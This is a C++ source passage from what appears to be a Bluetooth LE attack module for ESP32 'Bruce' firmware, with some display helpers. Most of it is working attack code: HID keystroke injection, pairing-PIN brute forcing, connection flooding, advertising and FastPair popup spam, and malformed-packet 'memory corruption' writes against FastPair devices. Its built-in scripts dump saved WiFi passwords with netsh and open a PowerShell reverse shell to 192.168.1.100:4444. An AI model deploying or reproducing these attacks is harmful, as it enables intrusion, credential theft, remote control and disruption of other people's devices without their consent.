        std::string uuidStr = ch->getUUID().toString();
        if ((uuidStr.find("2a4d") != std::string::npos || uuidStr.find("2a22") != std::string::npos ||
             uuidStr.find("2a32") != std::string::npos) &&
            ch->canWrite()) {
            pReportChar = ch;
            break;
        }
    }

    if (!pReportChar) {
        showAttackResult(false, "No writable HID characteristic");
        pClient->disconnect();
        BLEStateManager::unregisterClient(pClient);
        NimBLEDevice::deleteClient(pClient);
        return false;
    }

    uint8_t enterKey[] = {0x00, 0x00, 0x28, 0x00, 0x00, 0x00, 0x00, 0x00};
    uint8_t windowsKey[] = {0x00, 0x08, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00};
    uint8_t nullReport[] = {0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00};

    bool sent1 = pReportChar->writeValue(enterKey, sizeof(enterKey), true);
    delay(300);
    bool sent2 = pReportChar->writeValue(windowsKey, sizeof(windowsKey), true);
    delay(300);
    bool sent3 = pReportChar->writeValue(nullReport, sizeof(nullReport), true);

    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);
    cleanup.disable();
    delay(300);

    int written = (sent1 ? 1 : 0) + (sent2 ? 1 : 0) + (sent3 ? 1 : 0);
    if (written) showAttackResult(true, (String(written) + "/3 HID reports written").c_str());
    else showAttackResult(false, "Failed to send keystrokes");
    return written > 0;
}

//=============================================================================
// Pairing Attack Service
//=============================================================================

bool PairingAttackServiceClass::bruteForcePIN(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    if (!confirmAttack("Attempt PIN brute force?")) return false;

    const char *commonPins[] = {
        "0000",
        "1234",
        "1111",
        "2222",
        "3333",
        "4444",
        "5555",
        "6666",
        "7777",
        "8888",
        "9999",
        "1212",
        "1004",
        "2000",
        "3000",
        nullptr
    };

    bool success = false;
    for (int i = 0; commonPins[i] != nullptr; i++) {
        if (check(EscPress)) break;
        showAttackProgress(String("Trying PIN: " + String(commonPins[i])).c_str(), TFT_YELLOW);

        BLEStateManager::deinitBLE(true);
        if (bleSuiteDelayEsc(300)) break;
        if (!BLEStateManager::initBLE("Bruce-PINBrute", ESP_PWR_LVL_P9)) break;
        NimBLEDevice::setSecurityAuth(true, true, true);
        NimBLEDevice::setSecurityIOCap(BLE_HS_IO_KEYBOARD_ONLY);
        // The PIN is only tested if it is handed to the stack before pairing.
        NimBLEDevice::setSecurityPasskey((uint32_t)strtoul(commonPins[i], nullptr, 10));

        NimBLEClient *pClient = NimBLEDevice::createClient();
        if (pClient) {
            BLEStateManager::registerClient(pClient);
            pClient->setConnectTimeout(5 * 1000);
            if (pClient->connect(target, true)) {
                // Connection alone proves nothing: request pairing so the stack
                // actually submits the passkey.
                bool paired = pClient->secureConnection();
                if (paired) {
                    showAttackProgress(String("Paired with PIN: " + String(commonPins[i])).c_str(), TFT_GREEN);
                    success = true;

                    std::vector<String> lines = {
                        "PIN BRUTE FORCE SUCCESS",
                        String("Target: ") + String(target.toString().c_str()),
                        String("PIN: ") + String(commonPins[i]),
                        "",
                        "Pairing accepted this PIN",
                    };
                    showDeviceInfoScreen("PIN CRACKED", lines, TFT_GREEN, TFT_BLACK);
                    pClient->disconnect();
                    BLEStateManager::unregisterClient(pClient);
                    NimBLEDevice::deleteClient(pClient);
                    break;
                }
            }
            BLEStateManager::unregisterClient(pClient);
            NimBLEDevice::deleteClient(pClient);
        }
        if (bleSuiteDelayEsc(500)) break;
    }

    cleanup.disable();
    if (!success) showAttackResult(false, "All common PINs rejected");
    return success;
}

//=============================================================================
// DoS Attack Service
//=============================================================================

bool DoSAttackServiceClass::connectionFlood(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    if (!confirmAttack("WARNING: This may disrupt BLE. Continue?")) return false;
    showAttackProgress("Starting connection flood...", TFT_ORANGE);

    int connects = 0;
    int refused = 0;
    const int MAX_ATTEMPTS = 20;
    for (int i = 0; i < MAX_ATTEMPTS; i++) {
        if (check(EscPress)) break;
        showAttackProgress(
            String("Flood attempt " + String(i + 1) + "/" + String(MAX_ATTEMPTS)).c_str(), TFT_YELLOW
        );

        BLEStateManager::deinitBLE(true);
        if (bleSuiteDelayEsc(100)) break;
        if (!BLEStateManager::initBLE("Bruce-Flooder", ESP_PWR_LVL_P9)) break;

        NimBLEClient *pClient = NimBLEDevice::createClient();
        if (pClient) {
            BLEStateManager::registerClient(pClient);
            pClient->setConnectTimeout(2 * 1000);
            if (pClient->connect(target, false)) connects++;
            else refused++;
            BLEStateManager::unregisterClient(pClient);
            NimBLEDevice::deleteClient(pClient);
        }
        if (bleSuiteDelayEsc(50)) break;
    }

    cleanup.disable();

    // A device accepting a connection is its normal job, not a flood effect.
    // Report what the radio measured so a "success" means something happened.
    std::vector<String> lines = {
        "CONNECTION FLOOD",
        "Target: " + String(target.toString().c_str()),
        "",
        "Attempts: " + String(MAX_ATTEMPTS),
        "Accepted: " + String(connects),
        "Refused/timeout: " + String(refused),
        "",
        connects == 0 ? "Target refused every attempt" : "Target kept accepting links",
    };
    bool worked = connects > 0;
    showDeviceInfoScreen(worked ? "FLOOD RESULT" : "NO EFFECT", lines, worked ? TFT_ORANGE : TFT_RED, TFT_WHITE);
    return worked;
}

bool DoSAttackServiceClass::advertisingSpam(NimBLEAddress target) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    if (!confirmAttack("WARNING: This will spam BLE ads. Continue?")) return false;
    showAttackProgress("Starting advertising spam...", TFT_ORANGE);

    BLEStateManager::deinitBLE(true);
    if (bleSuiteDelayEsc(300)) return false;
    if (!BLEStateManager::initBLE("Bruce-Spammer", ESP_PWR_LVL_P9)) return false;

    NimBLEAdvertising *pAdvertising = NimBLEDevice::getAdvertising();
    if (!pAdvertising) {
        showAttackResult(false, "Failed to get advertising");
        return false;
    }

    // One explicit AD sequence. Manufacturer data (12 B) + the 15-byte name plus
    // a 128-bit UUID (18 B) overflows the 31-byte legacy PDU, and NimBLE drops
    // the overflow without an error the caller ever checked.
    BLEAdvertisementData adv;
    adv.setFlags(0x06);
    uint8_t spamData[] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    adv.setManufacturerData(spamData, sizeof(spamData));
    adv.setName("Bruce-Spammer");
    pAdvertising->setAdvertisementData(adv);
    // Non-connectable: with a connectable advertiser a single willing peer ends
    // the spam by connecting, and the Flags element becomes mandatory in a PDU
    // that has no room left for it. Discoverable NON as well, otherwise NimBLE
    // falls back to ADV_SCAN_IND.
    pAdvertising->setConnectableMode(BLE_GAP_CONN_MODE_NON);
    pAdvertising->setDiscoverableMode(BLE_GAP_DISC_MODE_NON);

    const int SPAM_DURATION = 10000;
    unsigned long startTime = millis();
    int spamCount = 0;

    while (millis() - startTime < SPAM_DURATION) {
        if (check(EscPress)) break;
        // Only count a cycle the host actually accepted.
        bool started = pAdvertising->start(0);
        if (bleSuiteDelayEsc(100)) {
            pAdvertising->stop();
            break;
        }
        pAdvertising->stop();
        if (bleSuiteDelayEsc(50)) break;
        if (started) spamCount++;
        if (spamCount % 10 == 0)
            showAttackProgress(
                String("Spammed " + String(spamCount) + " advertisements").c_str(), TFT_YELLOW
            );
    }

    pAdvertising->stop();
    cleanup.disable();
    // spamCount is advertisement *cycles* completed, which is what the radio
    // actually did; the radio never reports a per-packet count.
    bool sent = spamCount > 0;
    if (sent) showAttackResult(true, String("Sent " + String(spamCount) + " ad cycles").c_str());
    else showAttackResult(false, "No advertisement was sent");
    return sent;
}

//=============================================================================
// File Operations
//=============================================================================

//=============================================================================
// Shared UI helpers
//
// Every screen here used to hardcode its own frame, palette and pixel grid.
// The grid assumed a tall panel: on a 135px Cardputer the menus fit two rows
// and the device list exactly one, which is why a long list lost all sense of
// place. These helpers derive the layout from the display and take every
// colour from the active theme, so the suite matches the rest of Bruce.
//=============================================================================

struct BleUiGeom {
    int listL, listW; // list rectangle
    int top;          // first row
    int rowH;
    int rows;  // rows that actually fit
    int footY; // hint / position line
};

static BleUiGeom bleUiGeom() {
    BleUiGeom g;
    g.listL = 8;
    g.listW = tftWidth - 16;
    g.top = BORDER_PAD_Y + 8 * FM + 3; // just below the Bruce title
    g.footY = tftHeight - 8 * FP - 6;
    g.rowH = 8 * FP + 6;
    int avail = g.footY - g.top - 2;
    if (avail < g.rowH) avail = g.rowH;
    g.rows = avail / g.rowH;
    if (g.rows < 1) g.rows = 1;
    return g;
}

// Secondary and highlight shades of the theme, using the core helper so this
// module stops inventing its own fixed greys and whites.
static uint16_t bleDim() { return getColorVariation(bruceConfig.priColor, 8, -1); }
static uint16_t bleAccent() { return getColorVariation(bruceConfig.priColor, 8, 1); }

// Trims to fit `maxPx`, measuring real glyph width instead of counting
// characters, so proportional titles and names stop overflowing.
static String bleFit(const String &text, int maxPx) {
    if (maxPx <= 0) return "";
    if (tft.textWidth(text.c_str()) <= maxPx) return text;
    String s = text;
    while (s.length() > 1 && tft.textWidth((s + "..").c_str()) > maxPx) s.remove(s.length() - 1);
    return s + "..";
}

// Legacy call sites pass a fixed TFT_ constant to say how bad the news is,
// chosen back when it was the background of a full-screen flood. Several pass
// TFT_BLACK, which is invisible once the screen follows the theme, so map the
// intent onto a marker colour instead of drawing it as text.
static uint16_t bleSeverity(uint16_t legacy) {
    switch (legacy) {
        case TFT_GREEN:
        case TFT_DARKGREEN: return TFT_GREEN;
        case TFT_RED: return TFT_RED;
        case TFT_ORANGE:
        case TFT_YELLOW: return TFT_ORANGE;
        default: return bruceConfig.priColor;
    }
}

// Splits `text` into lines that fit `w`, measuring glyphs rather than assuming
// a 6px cell.
static void bleWrapInto(const String &text, int w, std::vector<String> &out) {
    tft.setTextSize(FP);
    const int len = text.length();
    if (len == 0) {
        out.push_back("");
        return;
    }
    int start = 0;
    while (start < len) {
        int end = start, lastSpace = -1;
        while (end < len) {
            if (text.charAt(end) == ' ') lastSpace = end;
            if (tft.textWidth(text.substring(start, end + 1).c_str()) > w) break;
            end++;
        }
        int cut = (end >= len) ? len : (lastSpace > start ? lastSpace : end);
        out.push_back(text.substring(start, cut));
        start = (cut < len && text.charAt(cut) == ' ') ? cut + 1 : cut;
    }
}

// Four-step signal meter, so RSSI reads at a glance instead of as a number.
static void bleDrawRssi(int x, int y, int rssi, uint16_t color) {
    int bars = 0;
    if (rssi > -55) bars = 4;
    else if (rssi > -68) bars = 3;
    else if (rssi > -80) bars = 2;
    else if (rssi > -92) bars = 1;
    for (int i = 0; i < 4; i++) {
        int h = 2 + i * 2;
        if (i < bars) tft.fillRect(x + i * 3, y + 8 - h, 2, h, color);
        else tft.drawFastHLine(x + i * 3, y + 7, 2, color);
    }
}

typedef std::function<void(int idx, int x, int y, int w, bool selected)> BleRowDrawer;

// Scrollable list wearing the standard Bruce frame. Returns the chosen index or
// -1 when the user backs out; `cursor` carries the selection in and out so a
// menu reopens where it was left. Only the list body is repainted between key
// presses, so moving the cursor no longer flashes the whole screen.
static int bleListLoop(
    const char *title, int count, const String &hint, BleRowDrawer drawRow, int *cursor = nullptr
) {
    if (count <= 0) return -1;
    BleUiGeom g = bleUiGeom();
    int sel = (cursor && *cursor >= 0 && *cursor < count) ? *cursor : 0;
    int off = 0, lastSel = -1, lastOff = -1;

    if (sel >= g.rows) off = sel - g.rows + 1;
    drawMainBorderWithTitle(title);

    for (;;) {
        if (sel != lastSel || off != lastOff) {
            tft.setTextSize(FP);
            for (int i = 0; i < g.rows; i++) {
                int y = g.top + i * g.rowH;
                int idx = off + i;
                bool selected = (idx == sel);
                tft.fillRect(
                    g.listL,
                    y - 2,
                    g.listW,
                    g.rowH,
                    selected ? bruceConfig.priColor : bruceConfig.bgColor
                );
                if (idx < count) drawRow(idx, g.listL + 3, y, g.listW - 6, selected);
            }

            // Position readout: the list is windowed, so say where we are.
            tft.fillRect(g.listL, g.footY, g.listW, 8 * FP, bruceConfig.bgColor);
            tft.setTextSize(FP);
            String pos = String(sel + 1) + "/" + String(count);
            int posW = tft.textWidth(pos.c_str());
            tft.setTextColor(bleDim(), bruceConfig.bgColor);
            tft.drawString(bleFit(hint, g.listW - posW - 8), g.listL, g.footY, 1);
            tft.setTextColor(bruceConfig.priColor, bruceConfig.bgColor);
            tft.drawRightString(pos, g.listL + g.listW, g.footY, 1);

            lastSel = sel;
            lastOff = off;
            if (cursor) *cursor = sel;
        }

        if (check(EscPress)) return -1;
        else if (check(PrevPress) || check(UpPress)) sel = (sel > 0) ? sel - 1 : count - 1;
        else if (check(NextPress) || check(DownPress)) sel = (sel < count - 1) ? sel + 1 : 0;
        else if (check(SelPress)) {
            if (cursor) *cursor = sel;
            return sel;
        }

        if (sel < off) off = sel;
        if (sel >= off + g.rows) off = sel - g.rows + 1;
        if (off > count - g.rows) off = std::max(0, count - g.rows);
        if (off < 0) off = 0;
        vTaskDelay(20 / portTICK_PERIOD_MS);
    }
}

// Numbered text rows, used by the menus.
static BleRowDrawer bleTextRow(const char *const *items) {
    return [items](int idx, int x, int y, int w, bool sel) {
        uint16_t fg = sel ? bruceConfig.bgColor : bruceConfig.priColor;
        uint16_t bg = sel ? bruceConfig.priColor : bruceConfig.bgColor;
        const int cw = FP * LW;
        tft.setTextColor(fg, bg);
        tft.drawString(String(idx + 1) + ".", x, y, 1);
        tft.drawString(bleFit(items[idx], w - 4 * cw), x + 4 * cw, y, 1);
    };
}

String selectFileFromSD() {
    if (!setupSdCard()) {
        showErrorMessage("SD Card not found");
        return "";
    }

    const int MAX_FILES = 30;
    String files[MAX_FILES];
    int fileCount = 0;

    File root = SD.open("/");
    if (!root) {
        showErrorMessage("Cannot open SD");
        return "";
    }

    File file = root.openNextFile();
    while (file && fileCount < MAX_FILES) {
        String filename = file.name();
        if (!file.isDirectory() && (filename.endsWith(".txt") || filename.endsWith(".ducky") ||
                                    filename.endsWith(".TXT") || filename.endsWith(".DUCKY"))) {
            files[fileCount++] = filename;
        }
        file = root.openNextFile();
    }
    root.close();

    if (fileCount == 0) {
        showErrorMessage("No files found");
        return "";
    }

    // Rows own their own drawing so the file list follows the same geometry and
    // palette as every other list in the suite.
    BleRowDrawer row = [&files](int idx, int x, int y, int w, bool sel) {
        tft.setTextSize(FP);
        tft.setTextColor(
            sel ? bruceConfig.bgColor : bruceConfig.priColor,
            sel ? bruceConfig.priColor : bruceConfig.bgColor
        );
        tft.drawString(bleFit(files[idx], w), x, y, 1);
    };

    int cursor = 0;
    int chosen = bleListLoop("SD Files", fileCount, "SEL open  ESC back", row, &cursor);
    return (chosen < 0) ? String("") : files[chosen];
}

bool loadScriptFromSD(const String &filename) {
    if (!setupSdCard()) {
        showErrorMessage("SD Card failed");
        return false;
    }

    File file = SD.open(filename);
    if (!file) {
        String errorMsg = "Cannot open file: " + filename;
        showErrorMessage(errorMsg.c_str());
        return false;
    }

    globalScript = "";
    while (file.available()) globalScript += (char)file.read();
    file.close();

    if (globalScript.length() == 0) {
        showErrorMessage("File is empty");
        return false;
    }
    return true;
}

String getScriptFromUser() {
    const int MAX_SCRIPTS = 10;
    String scripts[MAX_SCRIPTS];
    int scriptCount = 0;

    scripts[scriptCount++] = "Example: Open Calculator";
    scripts[scriptCount++] = "Example: Open CMD/Terminal";
    scripts[scriptCount++] = "Example: WiFi Credentials";
    scripts[scriptCount++] = "Example: Reverse Shell";
    scripts[scriptCount++] = "Example: Rickroll";
    scripts[scriptCount++] = "Load from SD";
    scripts[scriptCount++] = "Cancel";

    BleRowDrawer row = [&scripts](int idx, int x, int y, int w, bool sel) {
        tft.setTextSize(FP);
        tft.setTextColor(
            sel ? bruceConfig.bgColor : bruceConfig.priColor,
            sel ? bruceConfig.priColor : bruceConfig.bgColor
        );
        tft.drawString(bleFit(scripts[idx], w), x, y, 1);
    };

    int cursor = 0;
    int chosen = bleListLoop("Select Script", scriptCount, "SEL run  ESC back", row, &cursor);
    if (chosen < 0 || chosen == scriptCount - 1) return ""; // cancelled

    if (scripts[chosen] == "Load from SD") {
        String filename = selectFileFromSD();
        if (!filename.isEmpty() && loadScriptFromSD(filename)) return globalScript;
        return "";
    }

    String scriptName = scripts[chosen].startsWith("Example: ") ? scripts[chosen].substring(9) : "";
    if (scriptName == "Open Calculator") {
        return "GUI r\nDELAY 500\nSTRING calc\nDELAY 300\nENTER";
    } else if (scriptName == "Open CMD/Terminal") {
        return "GUI r\nDELAY 500\nSTRING cmd\nDELAY 300\nENTER";
    } else if (scriptName == "WiFi Credentials") {
        return "GUI r\nDELAY 500\nSTRING cmd\nDELAY 300\nENTER\nDELAY 500\nSTRING netsh wlan "
               "show profile name=* key=clear\nDELAY 300\nENTER";
    } else if (scriptName == "Reverse Shell") {
        return "GUI r\nDELAY 500\nSTRING powershell -w h -NoP -NonI -Exec Bypass $client = "
               "New-Object System.Net.Sockets.TCPClient('192.168.1.100',4444);$stream = "
               "$client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = "
               "$stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName "
               "System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | "
               "Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = "
               "([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$"
               "sendbyte.Length);$stream.Flush()};$client.Close()\nENTER";
    } else if (scriptName == "Rickroll") {
        return "GUI r\nDELAY 500\nSTRING https://www.youtube.com/watch?v=dQw4w9WgXcQ\nDELAY "
               "300\nENTER";
    }
    return "";
}

//=============================================================================
// FastPair Exploit Engine
//=============================================================================

bool FastPairExploitEngine::smartExploit(NimBLEAddress target) {
    if (isSamsungDevice(target)) {
        return exploitSamsungFastPair(target);
    } else {
        return exploitGoogleFastPair(target);
    }
}

bool FastPairExploitEngine::exploitSamsungFastPair(NimBLEAddress target) {
    return exploitFastPairConnection(target, FP_EXPLOIT_ALL);
}

bool FastPairExploitEngine::exploitGoogleFastPair(NimBLEAddress target) {
    return exploitFastPairConnection(target, FP_EXPLOIT_ALL);
}

std::vector<FastPairDeviceInfo> FastPairExploitEngine::scanForFastPairDevices(int duration) {
    discoveredDevices.clear();
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    showAttackProgress("Scanning for FastPair devices...", TFT_CYAN);
    BLEStateManager::initBLE("FastPair-Scanner", ESP_PWR_LVL_P9);

    NimBLEScan *pScan = NimBLEDevice::getScan();
    if (!pScan) return discoveredDevices;

    pScan->setActiveScan(true);
    pScan->setInterval(SCAN_INT);
    pScan->setWindow(SCAN_WINDOW);
    pScan->setMaxResults(0xFF);

    NimBLEScanResults results = pScan->getResults(duration * 1000, false);

    for (int i = 0; i < results.getCount(); i++) {
        const NimBLEAdvertisedDevice *device = results.getDevice(i);
        String name = bleAdvertisementLabel(device, false);
        int rssi = device->getRSSI();

        uint32_t modelId = bleFastPairModelFromAdvertisement(device);
        bool hasFastPair =
            modelId != 0 || device->isAdvertisingService(NimBLEUUID((uint16_t)0xFE2C)) ||
            device->getServiceData(NimBLEUUID((uint16_t)0xFE2C)).size() > 0;

        if (hasFastPair) {
            FastPairDeviceInfo info;
            info.address = device->getAddress();
            // No identity yet: fall back to the advertised descriptor before
            // resorting to "Unknown FastPair", which hides what the device is.
            String displayName = name;
            if (!displayName.length()) displayName = bleAdvertisementLabel(device, true);
            info.name = displayName.length() ? displayName : String("Unknown FastPair");
            info.rssi = rssi;
            info.supportsFastPair = hasFastPair;
            info.connected = false;
            info.modelId = modelId;
            info.deviceType = getDeviceTypeFromModelId(modelId);

            if (isSamsungDevice(info.address)) { info.deviceType += " (Samsung)"; }

            discoveredDevices.push_back(info);
            showAttackProgress(
                String("Found: " + info.name + " (" + info.deviceType + ")").c_str(), TFT_GREEN
            );
        }
    }

    pScan->stop();
    return discoveredDevices;
}

bool FastPairExploitEngine::exploitFastPairConnection(NimBLEAddress target, FastPairExploitType exploitType) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    showAttackProgress("Preparing FastPair exploit...", TFT_ORANGE);
    BLEAttackManager bleManager;
    bleManager.prepareForConnection();

    NimBLEClient *pClient = nullptr;
    if (!bleManager.connectToDevice(target, &pClient, true)) {
        showAttackProgress("Failed to connect to device", TFT_RED);
        return false;
    }

    BLEStateManager::registerClient(pClient);
    showAttackProgress("Connected! Finding FastPair service...", TFT_GREEN);

    NimBLERemoteService *pFastPairService = pClient->getService(NimBLEUUID((uint16_t)0xFE2C));
    if (!pFastPairService) {
        showAttackProgress("No FastPair service found", TFT_RED);
        pClient->disconnect();
        return false;
    }

    NimBLERemoteCharacteristic *pKBPChar = findKBPCharacteristic(pFastPairService);
    if (!pKBPChar) {
        showAttackProgress("No KBP characteristic found", TFT_RED);
        pClient->disconnect();
        return false;
    }

    bool exploitSuccess = false;
    switch (exploitType) {
        case FP_EXPLOIT_MEMORY_CORRUPTION: exploitSuccess = executeMemoryCorruption(pKBPChar); break;
        case FP_EXPLOIT_STATE_CONFUSION: exploitSuccess = executeStateConfusion(pKBPChar); break;
        case FP_EXPLOIT_CRYPTO_OVERFLOW: exploitSuccess = executeCryptoOverflow(pKBPChar); break;
        case FP_EXPLOIT_HANDSHAKE_FAULT: exploitSuccess = executeHandshakeFault(pKBPChar); break;
        case FP_EXPLOIT_RAPID_CONNECTION: exploitSuccess = executeRapidConnection(target, pKBPChar); break;
        case FP_EXPLOIT_ALL: exploitSuccess = executeAllExploits(pKBPChar, target); break;
    }

    pClient->disconnect();
    BLEStateManager::unregisterClient(pClient);
    NimBLEDevice::deleteClient(pClient);

    if (exploitSuccess) {
        showAttackProgress("FastPair exploit successful!", TFT_GREEN);
        logExploitResult(target, exploitType, true);
    } else {
        showAttackProgress("FastPair exploit failed", TFT_RED);
        logExploitResult(target, exploitType, false);
    }
    return exploitSuccess;
}

void FastPairExploitEngine::spamFastPairPopups(FastPairPopupType popupType, int count) {
    AutoCleanup cleanup([]() { BLEStateManager::deinitBLE(true); });

    showAttackProgress("Starting FastPair popup spam...", TFT_PURPLE);

    for (int i = 0; i < count; i++) {
        if (check(EscPress)) break;

        uint8_t mac[6];
        generateRandomMac(mac);
        uint32_t modelId = selectModelForPopup(popupType);

        BLEStateManager::initBLE("", ESP_PWR_LVL_P9);
        NimBLEAdvertising *pAdvertising = NimBLEDevice::getAdvertising();

        if (pAdvertising) {
            uint8_t fpData[14];
            createFastPairAdvertisement(fpData, modelId);
            // createFastPairAdvertisement() already returns a complete AD
            // sequence: `03 03 2C FE` (16-bit service UUID list) followed by
            // `06 16 2C FE <model>` (service data for 0xFE2C). Feeding that into
            // setManufacturerData() wrapped it a second time as manufacturer data
            // for the made-up company 0x0303, so Android's Fast Pair parser never
            // saw service data 0xFE2C and no popup could ever appear.
            BLEAdvertisementData adv;
            adv.addData(fpData, sizeof(fpData));
            // The random address was generated above and then thrown away, so
            // every packet went out on the same MAC and Android's duplicate
            // filter collapsed the whole run into one advertisement.
            bleSuiteApplyRandomAddress(mac);
            pAdvertising->setAdvertisementData(adv);
            // FastPair popups are broadcast-only; a connectable advertiser would
            // let a phone connect and silence the spam for the rest of the run.
            pAdvertising->setConnectableMode(BLE_GAP_CONN_MODE_NON);
            pAdvertising->setDiscoverableMode(BLE_GAP_DISC_MODE_NON);
            bool started = pAdvertising->start(0);
            delay(20);
            pAdvertising->stop();
            if (!started) continue;
        }

        BLEStateManager::deinitBLE(true);
        delay(50);

        if (i % 10 == 0) showAttackProgress(String("Sent " + String(i) + " popups").c_str(), TFT_PURPLE);
    }
    showAttackProgress("Popup spam completed", TFT_GREEN);
}

bool FastPairExploitEngine::testVulnerability(NimBLEAddress target) {
    showAttackProgress("Testing FastPair vulnerability...", TFT_CYAN);

    bool hasService = testServiceDiscovery(target);
    bool hasAccess = testCharacteristicAccess(target);
    bool overflowPossible = testBufferOverflow(target);
    bool stateConfused = testStateConfusion(target);
    bool crashed = overflowPossible || stateConfused;

    std::vector<String> results = {
        "FASTPAIR VULNERABILITY TEST",
        "Target: " + String(target.toString().c_str()),
        "FastPair service: " + String(hasService ? "EXPOSED" : "NOT FOUND"),
        "Writable characteristic: " + String(hasAccess ? "YES" : "NO"),
        "Link lost after big write: " + String(overflowPossible ? "YES" : "NO"),
        "Link lost on bad state: " + String(stateConfused ? "YES" : "NO"),
        "",
        String(
            crashed ? "Overall: POSSIBLY VULNERABLE"
                    : (hasService ? "Overall: EXPOSED, NO CONFIRMED CRASH" : "Overall: NO FASTPAIR")
        )
    };

    showDeviceInfoScreen("TEST RESULTS", results, crashed ? TFT_ORANGE : TFT_GREEN, TFT_BLACK);
    return crashed;
}

//=============================================================================
// FastPair Helpers
//=============================================================================

NimBLERemoteCharacteristic *FastPairExploitEngine::findKBPCharacteristic(NimBLERemoteService *service) {
    if (!service) return nullptr;

    const char *kbpUuids[] = {
        "a92ee202-5501-4e6b-90fb-79a8c1f2e5a8",
        "fe2c1234-8366-4814-8eb0-01de32100bea",
        "0000fe2c-0000-1000-8000-00805f9b34fb",
        nullptr
    };

    for (int i = 0; kbpUuids[i] != nullptr; i++) {
        NimBLERemoteCharacteristic *ch = service->getCharacteristic(NimBLEUUID(kbpUuids[i]));
        if (ch && ch->canWrite()) return ch;
    }

    const std::vector<NimBLERemoteCharacteristic *> &chars = service->getCharacteristics(true);
    for (auto &ch : chars) {
        if (ch->canWrite()) return ch;
    }
    return nullptr;
}

bool FastPairExploitEngine::executeMemoryCorruption(NimBLERemoteCharacteristic *pChar) {
    showAttackProgress("Executing memory corruption...", TFT_RED);

    uint8_t overflowPacket[512];
    memset(overflowPacket, 0x41, sizeof(overflowPacket));
    overflowPacket[0] = 0x00;
    overflowPacket[1] = 0x00;
    for (int i = 2; i < 67; i++) overflowPacket[i] = 0xFF;
    for (int i = 67; i < sizeof(overflowPacket); i++) overflowPacket[i] = i % 256;

    bool result = pChar->writeValue(overflowPacket, sizeof(overflowPacket), true);
    delay(100);
    return result;
}

bool FastPairExploitEngine::executeStateConfusion(NimBLERemoteCharacteristic *pChar) {
    showAttackProgress("Executing state confusion...", TFT_YELLOW);

    bool anySuccess = false;
    uint8_t invalidStates[][10] = {
        {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF},
        {0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00},
        {0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00},
        {0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00},
        {0x03, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00}
    };

    for (int i = 0; i < 5; i++) {
        bool sent = pChar->writeValue(invalidStates[i], 10, true);
        if (sent) anySuccess = true;
        delay(100);
    }
    return anySuccess;
}

bool FastPairExploitEngine::executeCryptoOverflow(NimBLERemoteCharacteristic *pChar) {
    showAttackProgress("Executing crypto overflow...", TFT_ORANGE);

    uint8_t malformedKey[67] = {0};
    malformedKey[0] = 0x00;
    malformedKey[1] = 0x00;
    malformedKey[2] = 0x04;
    for (int i = 3; i < 67; i++) malformedKey[i] = (i % 2 == 0) ? 0xFF : 0x00;

    bool result = pChar->writeValue(malformedKey, sizeof(malformedKey), true);
    delay(100);
    return result;
}

bool FastPairExploitEngine::executeHandshakeFault(NimBLERemoteCharacteristic *pChar) {
    showAttackProgress("Executing handshake fault...", TFT_CYAN);

    bool anySuccess = false;
    for (int i = 0; i < 10; i++) {
        uint8_t handshake[67] = {0};
        handshake[0] = 0x00;
        handshake[1] = 0x00;
        for (int j = 2; j < 67; j++) handshake[j] = esp_random() & 0xFF;

        bool sent = pChar->writeValue(handshake, sizeof(handshake), true);
        if (sent) anySuccess = true;
        delay(50);
    }
    return anySuccess;
}

bool FastPairExploitEngine::executeRapidConnection(NimBLEAddress target, NimBLERemoteCharacteristic *pChar) {
    showAttackProgress("Executing rapid connection attack...", TFT_MAGENTA);

    // pChar belongs to the caller's client. deinitBLE() below destroys that
    // client *and* its characteristic tree, so pChar must not be touched again
    // after the first iteration — that was a use-after-free. Each cycle now
    // rediscovers the KBP characteristic on its own fresh connection.
    (void)pChar;

    bool anySuccess = false;
    for (int i = 0; i < 20; i++) {
        BLEStateManager::deinitBLE(true);
        delay(10);

        BLEAttackManager bleManager;
        bleManager.prepareForConnection();

        NimBLEClient *pClient = nullptr;
        if (bleManager.connectToDevice(target, &pClient, true)) {
            // Only claim success when a FastPair KBP characteristic was found
            // and the write was accepted; a bare link-up is not an exploit.
            NimBLERemoteService *fastPair = pClient->getService(NimBLEUUID((uint16_t)0xFE2C));
            NimBLERemoteCharacteristic *kbp = findKBPCharacteristic(fastPair);
            if (kbp) {
                uint8_t junk[100];
                memset(junk, i % 256, sizeof(junk));
                if (kbp->writeValue(junk, sizeof(junk), true)) anySuccess = true;
            }
            pClient->disconnect();
            BLEStateManager::unregisterClient(pClient);
            NimBLEDevice::deleteClient(pClient);
        }
        delay(20);
    }
    return anySuccess;
}

bool FastPairExploitEngine::executeAllExploits(NimBLERemoteCharacteristic *pChar, NimBLEAddress target) {
    showAttackProgress("Executing all FastPair exploits...", TFT_RED);

    bool success = false;
    success |= executeMemoryCorruption(pChar);
    delay(200);
    success |= executeStateConfusion(pChar);
    delay(200);
    success |= executeCryptoOverflow(pChar);
    delay(200);
    success |= executeHandshakeFault(pChar);
    delay(200);
    success |= executeRapidConnection(target, pChar);
    return success;
}

uint32_t FastPairExploitEngine::selectModelForPopup(FastPairPopupType type) {
    switch (type) {
        case FP_POPUP_FUN: return randomFunModel();
        case FP_POPUP_PRANK: return randomPrankModel();
